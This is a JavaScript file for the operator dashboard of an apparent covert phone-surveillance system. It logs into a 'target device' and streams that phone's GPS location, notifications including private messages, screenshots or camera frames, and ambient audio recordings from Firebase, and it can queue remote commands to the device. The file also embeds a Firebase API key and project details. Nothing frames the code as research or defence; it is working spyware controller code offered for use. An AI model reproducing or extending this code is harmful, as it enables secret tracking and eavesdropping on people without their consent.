/* -------------------------------------------------------------
 * CORE SYSTEM ENGINE - GRACEFUL FIREBASE & ANDROID INTERFACE BRIDGE
 * ------------------------------------------------------------- */

// State caches for real-time telemetry updates
let telemetryCallback = null;
let mirrorCallback = null;
let notificationsCallback = null;
let audioCallback = null;

// Mock local databases for fallback/offline operations
const localDatabase = {
    deviceName: "Samsung Target Device",
    battery: 87,
    isCharging: true,
    lat: 31.2401,
    lng: 29.9678,
    notifications: [
        { id: "1", appName: "WhatsApp", title: "أحمد", content: "مرحبا! أين أنت الآن؟", timestamp: Date.now() - 60000 },
        { id: "2", appName: "System", title: "تحديث النظام", content: "تم تحديث قواعد الأمان بنجاح.", timestamp: Date.now() - 360000 }
    ],
    screenshots: [],
    audioLogs: [
        { url: "#", fileName: "rec_ambient_142.3gp", durationSec: 30, timestamp: Date.now() - 1200000 }
    ]
};

// -------------------------------------------------------------
// SECURE LOGIN & AUTH SERVICE USING TARGET DEVICE ID
// -------------------------------------------------------------
window.loginToConsole = function(deviceId) {
    if (deviceId && deviceId.trim().length >= 4) {
        sessionStorage.setItem("MATRIX_CONNECTED_DEVICE_ID", deviceId.trim());
        sessionStorage.setItem("MATRIX_SESSION_ACTIVE", "true");
        return true;
    }
    return false;
};

window.verifyAuth = function() {
    // If inside app WebView, don't force auth redirect
    if (typeof window.AndroidBridge !== 'undefined') {
        return;
    }
    const active = sessionStorage.getItem("MATRIX_SESSION_ACTIVE");
    const deviceId = sessionStorage.getItem("MATRIX_CONNECTED_DEVICE_ID");
    if (active !== "true" || !deviceId) {
        window.location.href = "index.html";
    }
};

window.logoutConsole = function() {
    sessionStorage.removeItem("MATRIX_SESSION_ACTIVE");
    sessionStorage.removeItem("MATRIX_CONNECTED_DEVICE_ID");
    window.location.href = "index.html";
};

// Check and initialize Firebase if imported (Browser mode)
let firestoreDb = null;
if (typeof firebase !== 'undefined') {
    if (!firebase.apps.length) {
        firebase.initializeApp(window.MATRIX_FIREBASE_CONFIG || {
            apiKey: "AIzaSyBtv10AgiJyxHXJdcry6twFMn2ayLDmvqU",
            authDomain: "device-streaming-d681f8a0.firebaseapp.com",
            projectId: "device-streaming-d681f8a0",
            storageBucket: "device-streaming-d681f8a0.firebasestorage.app",
            messagingSenderId: "54712903440",
            appId: "1:54712903440:web:332af1330ce6134b3c6795"
        });
    }
    firestoreDb = firebase.firestore();
}

const activeDeviceId = sessionStorage.getItem("MATRIX_CONNECTED_DEVICE_ID");

// -------------------------------------------------------------
// SECURE CLOUD SYNCHRONIZATION WITH FIRESTORE
// -------------------------------------------------------------
if (firestoreDb && activeDeviceId) {
    console.log(`📡 Real-time Firestore Connection Active for Device ID: ${activeDeviceId}`);

    // 1. Listen for dynamic telemetry
    firestoreDb.collection("my_phones").doc(activeDeviceId).onSnapshot((doc) => {
        if (doc.exists) {
            const data = doc.data();
            localDatabase.deviceName = data.device_name || "Device";
            localDatabase.battery = data.battery || 87;
            localDatabase.isCharging = data.is_charging !== undefined ? data.is_charging : false;
            if (data.location) {
                localDatabase.lat = data.location.lat || 31.2401;
                localDatabase.lng = data.location.lng || 29.9678;
            }
            if (telemetryCallback) {
                telemetryCallback(localDatabase);
            }
        }
    }, (error) => {
        console.error("Telemetry subscription failed: ", error);
    });

    // 2. Listen for Notifications subcollection
    firestoreDb.collection("my_phones").doc(activeDeviceId).collection("notifications")
        .orderBy("timestamp", "desc")
        .limit(100)
        .onSnapshot((snapshot) => {
            const list = [];
            snapshot.forEach((doc) => {
                const n = doc.data();
                list.push({
                    id: doc.id,
                    appName: n.app_name || "App",
                    title: n.title || "",
                    content: n.content || "",
                    timestamp: n.timestamp || Date.now()
                });
            });
            localDatabase.notifications = list;
            if (notificationsCallback) {
                notificationsCallback(list);
            }
        }, (error) => {
            console.error("Notifications subscription failed: ", error);
        });

    // 3. Listen for Screenshots / camera subcollection (latest captured images)
    firestoreDb.collection("my_phones").doc(activeDeviceId).collection("screenshots")
        .orderBy("timestamp", "desc")
        .limit(1)
        .onSnapshot((snapshot) => {
            if (!snapshot.empty) {
                const latestDoc = snapshot.docs[0].data();
                const url = latestDoc.image_url || "";
                let base64 = url;
                if (url.startsWith("data:image/jpeg;base64,")) {
                    base64 = url.replace("data:image/jpeg;base64,", "");
                }
                if (mirrorCallback) {
                    mirrorCallback(base64);
                }
            }
        }, (error) => {
            console.error("Screenshots subscription failed: ", error);
        });

    // 4. Listen for Audio recordings subcollection
    firestoreDb.collection("my_phones").doc(activeDeviceId).collection("audio_recordings")
        .orderBy("timestamp", "desc")
        .limit(50)
        .onSnapshot((snapshot) => {
            const list = [];
            snapshot.forEach((doc) => {
                const a = doc.data();
                list.push({
                    url: a.audio_url || "#",
                    fileName: a.file_name || `rec_${doc.id}.wav`,
                    durationSec: a.duration || 30,
                    timestamp: a.timestamp || Date.now()
                });
            });
            localDatabase.audioLogs = list;
            if (audioCallback) {
                audioCallback(list);
            }
        }, (error) => {
            console.error("Audio recordings subscription failed: ", error);
        });
} else {
    // Simulated updates fallback when offline/no Firebase
    setInterval(() => {
        localDatabase.battery = Math.max(1, Math.min(100, localDatabase.battery + (Math.random() > 0.6 ? 1 : -1)));
        if (Math.random() > 0.95) {
            localDatabase.isCharging = !localDatabase.isCharging;
        }
        localDatabase.lat += (Math.random() - 0.5) * 0.0005;
        localDatabase.lng += (Math.random() - 0.5) * 0.0005;

        if (telemetryCallback) telemetryCallback(localDatabase);
    }, 3000);
}

// -------------------------------------------------------------
// COMMAND DISPATCH SYSTEM
// -------------------------------------------------------------
window.sendRemoteCommand = function(command, argument = "") {
    console.log(`📡 Dispatching Remote Command: ${command} with argument: ${argument}`);
    
    // Mode A: WebView Direct bridge call (inside emulator WebView Setup)
    if (typeof window.AndroidBridge !== 'undefined') {
        window.AndroidBridge.submitLocalCommand(command, argument);
        return;
    }

    // Mode B: Fire Cloud Command Queue (Browser Console)
    const targetDevId = sessionStorage.getItem("MATRIX_CONNECTED_DEVICE_ID");
    if (firestoreDb && targetDevId) {
        firestoreDb.collection("commands").add({
            device_id: targetDevId,
            command: command,
            argument: argument,
            status: "pending",
            issuedAt: Date.now()
        }).then((ref) => {
            console.log("Command added to cloud queue: " + ref.id);
        }).catch((err) => {
            console.error("Failed to append cloud command: ", err);
        });
    }
};

// -------------------------------------------------------------
// DIRECT ANDROID BRIDGE INTERCEPTOR (JavaScriptInterface Binding)
// -------------------------------------------------------------
// If running inside the Android App's WebView Setup, register listener interfaces
if (typeof window.AndroidBridge !== 'undefined') {
    console.log("🟢 Android Bridge Detected! Enabling local synchronization.");
    
    // Periodically sync telemetry data from App directly
    setInterval(() => {
        try {
            const batteryJson = window.AndroidBridge.getBatteryState();
            const data = JSON.parse(batteryJson);
            localDatabase.battery = data.level;
            localDatabase.isCharging = data.charging;
            
            const gpsJson = window.AndroidBridge.getLocationState();
            const gps = JSON.parse(gpsJson);
            localDatabase.lat = gps.lat;
            localDatabase.lng = gps.lng;

            if (telemetryCallback) {
                telemetryCallback(localDatabase);
            }
        } catch(e) {
            console.error("Failed to sync metrics via AndroidBridge:", e);
        }
    }, 2000);

    // Sync Notifications from App directly
    window.updateNotificationsFromApp = function(jsonNotifs) {
        try {
            const list = JSON.parse(jsonNotifs);
            localDatabase.notifications = list;
            if (notificationsCallback) {
                notificationsCallback(list);
            }
        } catch(e) {
            console.error(e);
        }
    };

    // Sync Live mirror frames from App directly
    window.updateMirrorFrameFromApp = function(base64Frame) {
        if (mirrorCallback) {
            mirrorCallback(base64Frame);
        }
    };

    // Sync Audio recordings from App directly
    window.updateAudioRecordingsFromApp = function(jsonAudio) {
        try {
            const list = JSON.parse(jsonAudio);
            localDatabase.audioLogs = list;
            if (audioCallback) {
                audioCallback(list);
            }
        } catch(e) {
            console.error(e);
        }
    };
}

// -------------------------------------------------------------
// OBSERVERS SUBSCRIPTION WORKFLOWS
// -------------------------------------------------------------
window.bindDashboardTelemetry = function(cb) {
    telemetryCallback = cb;
    cb(localDatabase);
};

window.bindMirrorFrames = function(cb) {
    mirrorCallback = cb;
};

window.bindNotifications = function(cb) {
    notificationsCallback = cb;
    cb(localDatabase.notifications);
};

window.bindAudioLogs = function(cb) {
    audioCallback = cb;
    cb(localDatabase.audioLogs);
};

console.log("Core system script interface running.");
